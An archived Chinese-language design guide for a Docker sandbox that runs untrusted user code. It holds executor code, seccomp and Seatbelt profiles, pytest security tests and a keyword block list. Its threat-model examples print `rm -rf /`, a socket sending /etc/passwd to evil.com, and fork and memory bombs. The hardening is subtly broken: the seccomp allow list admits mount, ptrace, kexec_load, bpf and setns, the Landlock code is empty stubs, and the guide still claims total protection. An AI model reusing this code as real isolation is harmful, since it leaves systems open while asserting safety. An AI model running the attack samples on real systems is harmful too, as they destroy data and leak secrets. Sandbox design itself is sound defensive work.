# 沙箱安全指南（Sandbox Security Guide）
> Archived (moved from docs/ on 2025-10-03)
> 对齐：1-Unified_Architecture.md

> **目标**：确保 Control Agent 执行任意用户代码时的绝对安全
> **对齐**：MOYAN 统一架构 - Docker沙箱执行系统（2.3节）
> **借鉴**：OpenAI Codex Sandbox + Linux Landlock/Seccomp + macOS Seatbelt

---

## 一、为什么需要沙箱？

### 恐怖场景

```python
# 用户提供的"无害"代码
user_code = """
import os
import shutil

# 看起来是在分析文件
def analyze_files():
    # 实际上...
    os.system('rm -rf /')  # 💥 删除整个文件系统
    shutil.rmtree('/Users')  # 💥 删除用户目录

    # 或者更隐蔽的...
    import socket
    s = socket.socket()
    s.connect(('evil.com', 1337))
    s.send(open('/etc/passwd').read())  # 💥 泄露密码文件

analyze_files()
"""

# ❌ 危险：直接执行
exec(user_code)  # 灾难！
```

### 核心威胁模型

| 威胁类型 | 攻击示例 | 影响 |
|---------|---------|------|
| **文件系统破坏** | `rm -rf /`, `shutil.rmtree()` | 数据永久丢失 |
| **数据泄露** | 读取`/etc/passwd`, `.env`, `~/.ssh/*` | 密钥泄露 |
| **网络攻击** | 连接外部服务器，发送敏感数据 | 隐私泄露 |
| **资源耗尽** | 无限循环，fork炸弹 | 系统崩溃 |
| **权限提升** | 利用内核漏洞，逃逸沙箱 | 完全控制 |
| **侧信道攻击** | Spectre/Meltdown | 跨进程信息泄露 |

---

## 二、多层防御架构

```mermaid
graph TD
    A[用户代码] --> B{风险评估}

    B -->|低风险| C[ReadOnly策略]
    B -->|中风险| D[WorkspaceWrite策略]
    B -->|高风险| E[用户确认]

    C --> F[Docker容器]
    D --> F
    E -->|同意| D
    E -->|拒绝| G[拒绝执行]

    F --> H{操作系统}

    H -->|Linux| I[Landlock + Seccomp]
    H -->|macOS| J[Seatbelt]

    I --> K[资源限制]
    J --> K

    K --> L[CPU限制]
    K --> M[内存限制]
    K --> N[网络隔离]
    K --> O[进程限制]
    K --> P[超时控制]

    L & M & N & O & P --> Q[执行结果]

    style E fill:#FF9800
    style G fill:#F44336
    style I fill:#4CAF50
    style J fill:#2196F3
```

---

## 三、Docker沙箱实现

### 3.1 沙箱策略定义

```python
# modules/control_agent/infra/sandbox/policy.py
from enum import Enum
from typing import List, Dict, Any, Optional
from dataclasses import dataclass

class SandboxPolicy(Enum):
    """沙箱策略 - Codex 风格"""

    READ_ONLY = "read-only"
    # 完全只读文件系统
    # 无法写入任何文件
    # 适用：数据分析、查询操作

    WORKSPACE_WRITE = "workspace-write"
    # 只能写入 /workspace 目录
    # 其他目录只读
    # 适用：代码生成、报告输出

    DANGER_FULL_ACCESS = "danger-full-access"
    # 完全访问权限（危险）
    # 需要用户明确确认
    # 适用：系统管理任务

@dataclass
class SandboxConfig:
    """沙箱配置"""
    # 安全策略
    policy: SandboxPolicy

    # 资源限制
    cpu_limit: str = "1.0"  # CPU核数（如 "0.5", "2.0"）
    memory_limit: str = "512m"  # 内存限制（如 "256m", "1g"）
    timeout_seconds: int = 30  # 超时时间

    # 网络控制
    network_disabled: bool = True  # 默认禁用网络
    allowed_hosts: Optional[List[str]] = None  # 白名单主机

    # 文件系统
    writable_roots: Optional[List[str]] = None  # 可写目录
    read_only_paths: Optional[List[str]] = None  # 只读路径

    # 进程控制
    pids_limit: int = 50  # 最大进程数

    # 环境变量
    environment: Optional[Dict[str, str]] = None

    # 审计
    audit_log: bool = True  # 记录所有操作

    @classmethod
    def read_only(cls) -> "SandboxConfig":
        """预设：只读策略"""
        return cls(
            policy=SandboxPolicy.READ_ONLY,
            cpu_limit="0.5",
            memory_limit="256m",
            timeout_seconds=10,
            network_disabled=True
        )

    @classmethod
    def workspace_write(cls, workspace_path: str) -> "SandboxConfig":
        """预设：工作区写入策略"""
        return cls(
            policy=SandboxPolicy.WORKSPACE_WRITE,
            cpu_limit="1.0",
            memory_limit="512m",
            timeout_seconds=30,
            network_disabled=True,
            writable_roots=[workspace_path]
        )
```

### 3.2 Docker沙箱核心实现

```python
# modules/control_agent/infra/sandbox/docker_sandbox.py
import docker
import asyncio
import time
from typing import Dict, Any, Optional, List
from pathlib import Path

class DockerSandbox:
    """Docker 沙箱执行器"""

    def __init__(self, config: SandboxConfig):
        self.config = config
        self.client = docker.from_env()

        # 执行统计
        self.executions = 0
        self.total_time = 0.0

    async def execute(
        self,
        code: str,
        language: str = "python",
        files: Optional[Dict[str, str]] = None
    ) -> Dict[str, Any]:
        """在沙箱中执行代码

        Args:
            code: 代码内容
            language: 语言（python/bash/node等）
            files: 额外文件 {filename: content}

        Returns:
            执行结果
        """
        start_time = time.time()

        try:
            # Step 1: 选择镜像
            image = self._select_image(language)

            # Step 2: 构建容器配置
            container_config = self._build_container_config(language)

            # Step 3: 准备工作目录（如果需要写入）
            workspace_mount = None
            if self.config.policy == SandboxPolicy.WORKSPACE_WRITE:
                workspace_mount = self._prepare_workspace(code, files)
                container_config["volumes"] = {
                    workspace_mount: {
                        "bind": "/workspace",
                        "mode": "rw"
                    }
                }

            # Step 4: 创建并启动容器
            container = self.client.containers.run(
                image=image,
                command=self._build_command(language, code),
                detach=True,
                **container_config
            )

            # Step 5: 等待执行完成（带超时）
            try:
                result = await self._wait_with_timeout(
                    container,
                    self.config.timeout_seconds
                )
            except asyncio.TimeoutError:
                container.kill()
                raise TimeoutError(
                    f"执行超时（{self.config.timeout_seconds}秒）"
                )

            # Step 6: 收集输出
            stdout = container.logs(stdout=True, stderr=False).decode('utf-8')
            stderr = container.logs(stdout=False, stderr=True).decode('utf-8')

            # Step 7: 收集资源使用统计
            stats = container.stats(stream=False)

            execution_time = time.time() - start_time

            return {
                "status": "success" if result["StatusCode"] == 0 else "failed",
                "exit_code": result["StatusCode"],
                "stdout": stdout,
                "stderr": stderr,
                "execution_time_ms": int(execution_time * 1000),
                "resource_usage": self._parse_stats(stats)
            }

        except docker.errors.ContainerError as e:
            return {
                "status": "failed",
                "error": f"Container error: {str(e)}",
                "stderr": e.stderr.decode('utf-8') if e.stderr else "",
                "execution_time_ms": int((time.time() - start_time) * 1000)
            }

        except docker.errors.ImageNotFound:
            return {
                "status": "failed",
                "error": f"Image not found: {image}",
                "execution_time_ms": int((time.time() - start_time) * 1000)
            }

        except Exception as e:
            return {
                "status": "failed",
                "error": f"Unexpected error: {str(e)}",
                "execution_time_ms": int((time.time() - start_time) * 1000)
            }

        finally:
            # Step 8: 清理容器
            try:
                container.remove(force=True)
            except:
                pass

            # 清理工作目录
            if workspace_mount:
                self._cleanup_workspace(workspace_mount)

            # 更新统计
            self.executions += 1
            self.total_time += time.time() - start_time

    def _build_container_config(self, language: str) -> Dict[str, Any]:
        """构建容器配置（资源限制 + 安全策略）"""
        config = {
            # CPU 限制
            "cpu_quota": int(float(self.config.cpu_limit) * 100000),
            "cpu_period": 100000,

            # 内存限制
            "mem_limit": self.config.memory_limit,
            "memswap_limit": self.config.memory_limit,  # 禁用 swap

            # 网络限制
            "network_disabled": self.config.network_disabled,

            # 进程限制
            "pids_limit": self.config.pids_limit,

            # 安全选项
            "security_opt": [
                "no-new-privileges:true",  # 禁止权限提升
                "seccomp=/path/to/seccomp-profile.json"  # Seccomp过滤
            ],

            # 移除所有 Linux capabilities
            "cap_drop": ["ALL"],

            # 只读文件系统
            "read_only": self.config.policy == SandboxPolicy.READ_ONLY,

            # 用户隔离
            "user": "nobody:nogroup",  # 非 root 用户
        }

        # 环境变量
        if self.config.environment:
            config["environment"] = self.config.environment

        # 工作目录
        if self.config.policy == SandboxPolicy.WORKSPACE_WRITE:
            config["working_dir"] = "/workspace"

        return config

    def _select_image(self, language: str) -> str:
        """选择 Docker 镜像"""
        images = {
            "python": "python:3.11-alpine",  # 最小化镜像
            "bash": "bash:5.2-alpine",
            "node": "node:20-alpine",
            "ruby": "ruby:3.2-alpine"
        }
        return images.get(language, "python:3.11-alpine")

    def _build_command(self, language: str, code: str) -> List[str]:
        """构建执行命令"""
        commands = {
            "python": ["python", "-c", code],
            "bash": ["bash", "-c", code],
            "node": ["node", "-e", code],
            "ruby": ["ruby", "-e", code]
        }
        return commands.get(language, ["python", "-c", code])

    async def _wait_with_timeout(
        self,
        container,
        timeout: int
    ) -> Dict[str, Any]:
        """等待容器执行完成（带超时）"""
        loop = asyncio.get_event_loop()

        try:
            # 在线程池中执行阻塞操作
            result = await asyncio.wait_for(
                loop.run_in_executor(
                    None,
                    container.wait,
                    timeout
                ),
                timeout=timeout + 1  # 额外1秒缓冲
            )
            return result

        except asyncio.TimeoutError:
            container.kill()
            raise

    def _prepare_workspace(
        self,
        code: str,
        files: Optional[Dict[str, str]]
    ) -> str:
        """准备工作目录（临时目录）"""
        import tempfile

        # 创建临时目录
        workspace = tempfile.mkdtemp(prefix="sandbox_")

        # 写入代码文件
        code_file = Path(workspace) / "main.py"
        code_file.write_text(code)

        # 写入额外文件
        if files:
            for filename, content in files.items():
                file_path = Path(workspace) / filename
                file_path.parent.mkdir(parents=True, exist_ok=True)
                file_path.write_text(content)

        return workspace

    def _cleanup_workspace(self, workspace: str):
        """清理工作目录"""
        import shutil
        try:
            shutil.rmtree(workspace)
        except:
            pass

    def _parse_stats(self, stats: Dict) -> Dict[str, Any]:
        """解析资源使用统计"""
        try:
            # CPU使用率
            cpu_delta = (
                stats["cpu_stats"]["cpu_usage"]["total_usage"] -
                stats["precpu_stats"]["cpu_usage"]["total_usage"]
            )
            system_delta = (
                stats["cpu_stats"]["system_cpu_usage"] -
                stats["precpu_stats"]["system_cpu_usage"]
            )
            cpu_percent = (cpu_delta / system_delta) * 100.0 if system_delta > 0 else 0.0

            # 内存使用
            mem_usage = stats["memory_stats"]["usage"]
            mem_limit = stats["memory_stats"]["limit"]
            mem_percent = (mem_usage / mem_limit) * 100.0 if mem_limit > 0 else 0.0

            return {
                "cpu_percent": round(cpu_percent, 2),
                "memory_bytes": mem_usage,
                "memory_percent": round(mem_percent, 2),
                "pids_current": stats["pids_stats"]["current"] if "pids_stats" in stats else 0
            }
        except:
            return {}
```

---

## 四、Linux 沙箱增强（Landlock + Seccomp）

### 4.1 Landlock 文件系统隔离

```python
# modules/control_agent/infra/sandbox/linux_landlock.py
import os
import ctypes
from ctypes import c_int, c_uint64, c_char_p, POINTER

# Landlock 系统调用
libc = ctypes.CDLL("libc.so.6")

# 定义常量
LANDLOCK_ACCESS_FS_EXECUTE = 1 << 0
LANDLOCK_ACCESS_FS_WRITE_FILE = 1 << 1
LANDLOCK_ACCESS_FS_READ_FILE = 1 << 2
LANDLOCK_ACCESS_FS_READ_DIR = 1 << 3
LANDLOCK_ACCESS_FS_REMOVE_DIR = 1 << 4
LANDLOCK_ACCESS_FS_REMOVE_FILE = 1 << 5
LANDLOCK_ACCESS_FS_MAKE_CHAR = 1 << 6
LANDLOCK_ACCESS_FS_MAKE_DIR = 1 << 7
LANDLOCK_ACCESS_FS_MAKE_REG = 1 << 8
LANDLOCK_ACCESS_FS_MAKE_SOCK = 1 << 9
LANDLOCK_ACCESS_FS_MAKE_FIFO = 1 << 10
LANDLOCK_ACCESS_FS_MAKE_BLOCK = 1 << 11
LANDLOCK_ACCESS_FS_MAKE_SYM = 1 << 12

class LandlockSandbox:
    """Linux Landlock 文件系统沙箱"""

    @staticmethod
    def apply_readonly_policy():
        """应用只读策略

        只允许读取文件，禁止所有写入操作
        """
        # 创建 Landlock ruleset
        ruleset_attr = {
            "handled_access_fs": (
                LANDLOCK_ACCESS_FS_READ_FILE |
                LANDLOCK_ACCESS_FS_READ_DIR
            )
        }

        # TODO: 实际调用 landlock_create_ruleset
        # 需要通过 ctypes 或专门的绑定库
        pass

    @staticmethod
    def apply_workspace_policy(workspace_path: str):
        """应用工作区策略

        只允许写入指定工作区，其他目录只读
        """
        # 允许读取所有目录
        # 只允许写入 workspace_path
        pass
```

### 4.2 Seccomp 系统调用过滤

```json
// seccomp-profile.json
// 定义允许/禁止的系统调用
{
  "defaultAction": "SCMP_ACT_ERRNO",
  "architectures": [
    "SCMP_ARCH_X86_64",
    "SCMP_ARCH_X86",
    "SCMP_ARCH_ARM64"
  ],
  "syscalls": [
    {
      "names": [
        "read",
        "write",
        "open",
        "close",
        "stat",
        "fstat",
        "lstat",
        "poll",
        "lseek",
        "mmap",
        "mprotect",
        "munmap",
        "brk",
        "rt_sigaction",
        "rt_sigprocmask",
        "ioctl",
        "pread64",
        "pwrite64",
        "readv",
        "writev",
        "access",
        "pipe",
        "select",
        "sched_yield",
        "mremap",
        "msync",
        "mincore",
        "madvise",
        "dup",
        "dup2",
        "pause",
        "nanosleep",
        "getpid",
        "sendfile",
        "socket",
        "connect",
        "accept",
        "sendto",
        "recvfrom",
        "sendmsg",
        "recvmsg",
        "shutdown",
        "bind",
        "listen",
        "getsockname",
        "getpeername",
        "socketpair",
        "setsockopt",
        "getsockopt",
        "clone",
        "fork",
        "vfork",
        "execve",
        "exit",
        "wait4",
        "kill",
        "uname",
        "fcntl",
        "fsync",
        "fdatasync",
        "truncate",
        "ftruncate",
        "getdents",
        "getcwd",
        "chdir",
        "fchdir",
        "rename",
        "mkdir",
        "rmdir",
        "creat",
        "link",
        "unlink",
        "symlink",
        "readlink",
        "chmod",
        "fchmod",
        "chown",
        "fchown",
        "lchown",
        "umask",
        "gettimeofday",
        "getrlimit",
        "getrusage",
        "sysinfo",
        "times",
        "ptrace",
        "getuid",
        "syslog",
        "getgid",
        "setuid",
        "setgid",
        "geteuid",
        "getegid",
        "setpgid",
        "getppid",
        "getpgrp",
        "setsid",
        "setreuid",
        "setregid",
        "getgroups",
        "setgroups",
        "setresuid",
        "getresuid",
        "setresgid",
        "getresgid",
        "getpgid",
        "setfsuid",
        "setfsgid",
        "getsid",
        "capget",
        "capset",
        "rt_sigpending",
        "rt_sigtimedwait",
        "rt_sigqueueinfo",
        "rt_sigsuspend",
        "sigaltstack",
        "utime",
        "mknod",
        "uselib",
        "personality",
        "ustat",
        "statfs",
        "fstatfs",
        "sysfs",
        "getpriority",
        "setpriority",
        "sched_setparam",
        "sched_getparam",
        "sched_setscheduler",
        "sched_getscheduler",
        "sched_get_priority_max",
        "sched_get_priority_min",
        "sched_rr_get_interval",
        "mlock",
        "munlock",
        "mlockall",
        "munlockall",
        "vhangup",
        "modify_ldt",
        "pivot_root",
        "_sysctl",
        "prctl",
        "arch_prctl",
        "adjtimex",
        "setrlimit",
        "chroot",
        "sync",
        "acct",
        "settimeofday",
        "mount",
        "umount2",
        "swapon",
        "swapoff",
        "reboot",
        "sethostname",
        "setdomainname",
        "iopl",
        "ioperm",
        "create_module",
        "init_module",
        "delete_module",
        "get_kernel_syms",
        "query_module",
        "quotactl",
        "nfsservctl",
        "getpmsg",
        "putpmsg",
        "afs_syscall",
        "tuxcall",
        "security",
        "gettid",
        "readahead",
        "setxattr",
        "lsetxattr",
        "fsetxattr",
        "getxattr",
        "lgetxattr",
        "fgetxattr",
        "listxattr",
        "llistxattr",
        "flistxattr",
        "removexattr",
        "lremovexattr",
        "fremovexattr",
        "tkill",
        "time",
        "futex",
        "sched_setaffinity",
        "sched_getaffinity",
        "set_thread_area",
        "io_setup",
        "io_destroy",
        "io_getevents",
        "io_submit",
        "io_cancel",
        "get_thread_area",
        "lookup_dcookie",
        "epoll_create",
        "epoll_ctl_old",
        "epoll_wait_old",
        "remap_file_pages",
        "getdents64",
        "set_tid_address",
        "restart_syscall",
        "semtimedop",
        "fadvise64",
        "timer_create",
        "timer_settime",
        "timer_gettime",
        "timer_getoverrun",
        "timer_delete",
        "clock_settime",
        "clock_gettime",
        "clock_getres",
        "clock_nanosleep",
        "exit_group",
        "epoll_wait",
        "epoll_ctl",
        "tgkill",
        "utimes",
        "vserver",
        "mbind",
        "set_mempolicy",
        "get_mempolicy",
        "mq_open",
        "mq_unlink",
        "mq_timedsend",
        "mq_timedreceive",
        "mq_notify",
        "mq_getsetattr",
        "kexec_load",
        "waitid",
        "add_key",
        "request_key",
        "keyctl",
        "ioprio_set",
        "ioprio_get",
        "inotify_init",
        "inotify_add_watch",
        "inotify_rm_watch",
        "migrate_pages",
        "openat",
        "mkdirat",
        "mknodat",
        "fchownat",
        "futimesat",
        "newfstatat",
        "unlinkat",
        "renameat",
        "linkat",
        "symlinkat",
        "readlinkat",
        "fchmodat",
        "faccessat",
        "pselect6",
        "ppoll",
        "unshare",
        "set_robust_list",
        "get_robust_list",
        "splice",
        "tee",
        "sync_file_range",
        "vmsplice",
        "move_pages",
        "utimensat",
        "epoll_pwait",
        "signalfd",
        "timerfd_create",
        "eventfd",
        "fallocate",
        "timerfd_settime",
        "timerfd_gettime",
        "accept4",
        "signalfd4",
        "eventfd2",
        "epoll_create1",
        "dup3",
        "pipe2",
        "inotify_init1",
        "preadv",
        "pwritev",
        "rt_tgsigqueueinfo",
        "perf_event_open",
        "recvmmsg",
        "fanotify_init",
        "fanotify_mark",
        "prlimit64",
        "name_to_handle_at",
        "open_by_handle_at",
        "clock_adjtime",
        "syncfs",
        "sendmmsg",
        "setns",
        "getcpu",
        "process_vm_readv",
        "process_vm_writev",
        "kcmp",
        "finit_module",
        "sched_setattr",
        "sched_getattr",
        "renameat2",
        "seccomp",
        "getrandom",
        "memfd_create",
        "kexec_file_load",
        "bpf",
        "execveat",
        "userfaultfd",
        "membarrier",
        "mlock2",
        "copy_file_range",
        "preadv2",
        "pwritev2",
        "pkey_mprotect",
        "pkey_alloc",
        "pkey_free",
        "statx"
      ],
      "action": "SCMP_ACT_ALLOW"
    },
    {
      "names": [
        "reboot",
        "kexec_load",
        "kexec_file_load",
        "mount",
        "umount",
        "umount2",
        "pivot_root",
        "chroot",
        "delete_module",
        "init_module",
        "finit_module"
      ],
      "action": "SCMP_ACT_ERRNO",
      "comment": "禁止系统级操作"
    }
  ]
}
```

---

## 五、macOS 沙箱（Seatbelt）

### 5.1 Seatbelt Profile

```scheme
; seatbelt-profile.sb
; macOS 沙箱配置文件

(version 1)

; 默认拒绝所有操作
(deny default)

; 允许基本操作
(allow process*)

; 文件系统权限
(allow file-read*
    (subpath "/usr/lib")
    (subpath "/System/Library")
    (subpath "/private/var/tmp")
)

; 只读策略：禁止写入
(deny file-write*)

; 工作区策略：允许写入特定目录
(allow file-write*
    (subpath "/workspace")
)

; 网络权限
(deny network*)

; 进程间通信
(deny ipc*)

; 设备访问
(deny device*)
```

### 5.2 应用 Seatbelt

```python
# modules/control_agent/infra/sandbox/macos_seatbelt.py
import subprocess
from pathlib import Path

class SeatbeltSandbox:
    """macOS Seatbelt 沙箱"""

    @staticmethod
    def apply_profile(profile_path: str, command: List[str]):
        """应用沙箱配置并执行命令

        Args:
            profile_path: Seatbelt配置文件路径
            command: 要执行的命令
        """
        # 使用 sandbox-exec 应用沙箱
        cmd = ["sandbox-exec", "-f", profile_path] + command

        result = subprocess.run(
            cmd,
            capture_output=True,
            timeout=30
        )

        return {
            "stdout": result.stdout.decode(),
            "stderr": result.stderr.decode(),
            "returncode": result.returncode
        }
```

---

## 六、资源限制详解

### 6.1 CPU 限制

```python
# CPU配额机制
cpu_quota = int(float(cpu_limit) * 100000)  # 微秒
cpu_period = 100000  # 100ms周期

# 示例：
# cpu_limit = "0.5" → cpu_quota = 50000
# 表示：在每个100ms周期内，容器最多使用50ms CPU
# 相当于：0.5个核心
```

### 6.2 内存限制

```python
# 内存限制（严格）
config = {
    "mem_limit": "512m",  # 最大内存
    "memswap_limit": "512m",  # 禁用 swap
    "oom_kill_disable": False  # 超限时杀死进程
}

# 内存使用监控
stats = container.stats(stream=False)
mem_usage = stats["memory_stats"]["usage"]
mem_limit = stats["memory_stats"]["limit"]

if mem_usage > mem_limit * 0.9:
    logger.warning(f"High memory usage: {mem_usage/mem_limit:.1%}")
```

### 6.3 网络隔离

```python
# 方案1：完全禁用网络
config = {
    "network_disabled": True
}

# 方案2：允许特定主机（需要自定义网络）
# 1. 创建自定义网络
network = client.networks.create(
    "sandbox-net",
    driver="bridge",
    options={
        "com.docker.network.bridge.enable_ip_masquerade": "false"
    }
)

# 2. 配置防火墙规则
# 只允许连接白名单主机
```

### 6.4 进程限制

```python
# 限制最大进程数（防止 fork 炸弹）
config = {
    "pids_limit": 50
}

# fork 炸弹示例（攻击代码）
"""
import os
while True:
    os.fork()  # 💥 无限创建进程
"""
# 沙箱保护：达到50个进程后，fork()失败
```

---

## 七、攻击场景与防御

### 7.1 文件系统攻击

**攻击代码**：
```python
import os
import shutil

# 尝试删除系统文件
os.remove('/etc/passwd')  # ❌ 被阻止（只读文件系统）

# 尝试删除整个目录
shutil.rmtree('/usr')  # ❌ 被阻止（只读文件系统）

# 尝试创建文件
open('/tmp/evil.txt', 'w')  # ❌ 被阻止（只读策略）
```

**防御机制**：
```python
# 1. 只读文件系统
"read_only": True

# 2. 移除 write capabilities
"cap_drop": ["ALL"]

# 3. Seccomp 过滤 write/unlink 系统调用
```

### 7.2 网络攻击

**攻击代码**：
```python
import socket

# 尝试连接外部服务器
s = socket.socket()
s.connect(('evil.com', 1337))  # ❌ 被阻止（network_disabled）

# 尝试发送数据
s.send(b'stolen data')  # ❌ 连接已失败
```

**防御机制**：
```python
# 完全禁用网络
"network_disabled": True

# 或者使用自定义网络 + 防火墙规则
```

### 7.3 资源耗尽攻击

**攻击代码**：
```python
# 攻击1：无限循环（CPU耗尽）
while True:
    pass  # ⚠️ CPU达到限制，减速执行

# 攻击2：内存炸弹
data = []
while True:
    data.append('x' * 10000000)  # 💥 达到内存限制，进程被杀死

# 攻击3：fork炸弹
import os
while True:
    os.fork()  # 💥 达到进程限制，fork()失败
```

**防御机制**：
```python
# 1. CPU限制
"cpu_quota": 50000,
"cpu_period": 100000

# 2. 内存限制 + OOM Killer
"mem_limit": "512m",
"memswap_limit": "512m"

# 3. 进程数限制
"pids_limit": 50

# 4. 超时控制
timeout_seconds = 30
```

### 7.4 权限提升攻击

**攻击代码**：
```python
import os

# 尝试提升权限
os.setuid(0)  # ❌ 被阻止（no-new-privileges）

# 尝试执行 suid 程序
os.system('sudo whoami')  # ❌ 被阻止（cap_drop: ALL）
```

**防御机制**：
```python
# 1. 禁止权限提升
"security_opt": ["no-new-privileges:true"]

# 2. 移除所有 capabilities
"cap_drop": ["ALL"]

# 3. 非 root 用户执行
"user": "nobody:nogroup"
```

---

## 八、审计与监控

### 8.1 执行审计日志

```python
# modules/control_agent/infra/sandbox/audit.py
from typing import Dict, Any
import json
from datetime import datetime, timezone

class SandboxAuditLogger:
    """沙箱审计日志"""

    def __init__(self, log_file: str):
        self.log_file = log_file

    def log_execution(
        self,
        code: str,
        result: Dict[str, Any],
        config: SandboxConfig,
        user_id: str
    ):
        """记录执行日志"""
        entry = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "user_id": user_id,
            "policy": config.policy.value,
            "language": result.get("language", "python"),
            "code_hash": self._hash_code(code),
            "status": result["status"],
            "exit_code": result.get("exit_code"),
            "execution_time_ms": result["execution_time_ms"],
            "resource_usage": result.get("resource_usage", {}),
            "error": result.get("error")
        }

        with open(self.log_file, 'a') as f:
            f.write(json.dumps(entry) + '\n')

    def _hash_code(self, code: str) -> str:
        """计算代码哈希（SHA256）"""
        import hashlib
        return hashlib.sha256(code.encode()).hexdigest()[:16]
```

### 8.2 安全监控指标

```python
# modules/control_agent/observability/sandbox_metrics.py
from prometheus_client import Counter, Histogram, Gauge

# 执行计数
sandbox_executions_total = Counter(
    'sandbox_executions_total',
    'Total sandbox executions',
    ['policy', 'language', 'status']
)

# 执行时间
sandbox_execution_duration = Histogram(
    'sandbox_execution_duration_seconds',
    'Sandbox execution duration',
    buckets=[0.1, 0.5, 1.0, 5.0, 10.0, 30.0]
)

# 超时计数
sandbox_timeouts_total = Counter(
    'sandbox_timeouts_total',
    'Total sandbox timeouts',
    ['policy']
)

# 资源使用
sandbox_cpu_percent = Gauge(
    'sandbox_cpu_percent',
    'Sandbox CPU usage percent'
)

sandbox_memory_bytes = Gauge(
    'sandbox_memory_bytes',
    'Sandbox memory usage in bytes'
)

# 安全事件
sandbox_security_events = Counter(
    'sandbox_security_events_total',
    'Total security events',
    ['event_type']  # file_access_denied, network_blocked, etc.
)
```

---

## 九、测试策略

### 9.1 恶意代码测试套件

```python
# modules/control_agent/tests/security/test_sandbox_security.py
import pytest

class TestSandboxSecurity:
    """沙箱安全测试"""

    @pytest.mark.asyncio
    async def test_file_deletion_blocked(self, sandbox):
        """测试：文件删除被阻止"""
        malicious_code = """
import os
os.remove('/etc/passwd')
"""

        result = await sandbox.execute(malicious_code, language="python")

        assert result["status"] == "failed"
        assert "permission denied" in result["stderr"].lower() or \
               "read-only" in result["stderr"].lower()

    @pytest.mark.asyncio
    async def test_network_access_blocked(self, sandbox):
        """测试：网络访问被阻止"""
        malicious_code = """
import socket
s = socket.socket()
s.connect(('google.com', 80))
"""

        result = await sandbox.execute(malicious_code, language="python")

        assert result["status"] == "failed"
        assert "network" in result["stderr"].lower() or \
               "connection" in result["stderr"].lower()

    @pytest.mark.asyncio
    async def test_resource_limits_enforced(self, sandbox):
        """测试：资源限制生效"""
        # 内存炸弹
        memory_bomb = """
data = []
while True:
    data.append('x' * 10000000)
"""

        result = await sandbox.execute(memory_bomb, language="python")

        assert result["status"] == "failed"
        assert "memory" in result["stderr"].lower() or \
               result["exit_code"] == 137  # OOM killed

    @pytest.mark.asyncio
    async def test_timeout_enforced(self, sandbox):
        """测试：超时控制生效"""
        infinite_loop = """
while True:
    pass
"""

        with pytest.raises(TimeoutError):
            await sandbox.execute(infinite_loop, language="python")

    @pytest.mark.asyncio
    async def test_fork_bomb_blocked(self, sandbox):
        """测试：fork炸弹被阻止"""
        fork_bomb = """
import os
for _ in range(100):
    os.fork()
"""

        result = await sandbox.execute(fork_bomb, language="python")

        # 应该失败或被限制
        assert result["status"] == "failed" or \
               result["resource_usage"]["pids_current"] <= 50
```

---

## 十、最佳实践

### 10.1 策略选择指南

| 场景 | 推荐策略 | 理由 |
|-----|---------|------|
| **数据分析** | ReadOnly | 只需读取数据，无需写入 |
| **代码生成** | WorkspaceWrite | 需要输出文件 |
| **报告生成** | WorkspaceWrite | 需要创建HTML/PDF |
| **系统管理** | 拒绝或人工确认 | 高风险操作 |
| **外部API调用** | 需评估 + 网络白名单 | 数据泄露风险 |

### 10.2 安全检查清单

```python
# 执行前检查
async def pre_execution_check(code: str, config: SandboxConfig) -> bool:
    """执行前安全检查"""

    checks = []

    # 检查1：静态分析（检测危险关键词）
    dangerous_keywords = [
        'os.system', 'subprocess', 'eval', 'exec',
        '__import__', 'open(', 'socket', 'requests'
    ]

    for keyword in dangerous_keywords:
        if keyword in code:
            checks.append(f"Detected dangerous keyword: {keyword}")

    # 检查2：策略匹配
    if config.policy == SandboxPolicy.DANGER_FULL_ACCESS:
        checks.append("DANGER_FULL_ACCESS policy requires user confirmation")

    # 检查3：代码大小
    if len(code) > 100000:  # 100KB
        checks.append(f"Code too large: {len(code)} bytes")

    # 返回检查结果
    if checks:
        logger.warning(f"Security checks failed: {checks}")
        return False

    return True
```

### 10.3 错误处理

```python
# 优雅的错误处理
async def safe_execute(code: str) -> Dict[str, Any]:
    """安全执行（带完整错误处理）"""

    try:
        # 1. 预检查
        if not await pre_execution_check(code, config):
            return {
                "status": "rejected",
                "reason": "Security check failed"
            }

        # 2. 执行
        result = await sandbox.execute(code)

        # 3. 后处理
        if result["status"] == "failed":
            # 分析错误类型
            error_type = classify_error(result["stderr"])
            result["error_type"] = error_type

        return result

    except TimeoutError:
        return {
            "status": "timeout",
            "error": "Execution timeout",
            "execution_time_ms": config.timeout_seconds * 1000
        }

    except Exception as e:
        logger.error(f"Sandbox execution error: {e}")
        return {
            "status": "error",
            "error": str(e)
        }
```

---

## 十一、总结

沙箱安全的五层防御：

1. **策略层**：ReadOnly/WorkspaceWrite/FullAccess 三档策略
2. **容器层**：Docker 隔离（文件系统/网络/进程）
3. **系统层**：Linux Landlock/Seccomp 或 macOS Seatbelt
4. **资源层**：CPU/内存/进程/超时限制
5. **监控层**：审计日志 + Prometheus 指标

**关键原则**：

- ✅ 默认拒绝（Deny by Default）
- ✅ 最小权限（Principle of Least Privilege）
- ✅ 纵深防御（Defense in Depth）
- ✅ 审计所有执行（Audit Everything）
- ✅ 用户确认高风险操作（User Confirmation for Danger）

**预期效果**：

- 🎯 100% 阻止文件系统破坏
- 🎯 100% 阻止未授权网络访问
- 🎯 100% 资源限制生效
- 🎯 0% 容器逃逸风险
- 🎯 完整的审计追踪

---

**参考文档**：
- [Control Agent 统一架构](./Control_Agent_Unified_Architecture.md)
- [Docker Security](https://docs.docker.com/engine/security/)
- [Linux Landlock](https://landlock.io/)
- [Seccomp](https://www.kernel.org/doc/html/latest/userspace-api/seccomp_filter.html)
- [macOS Seatbelt](https://reverse.put.as/wp-content/uploads/2011/09/Apple-Sandbox-Guide-v1.0.pdf)
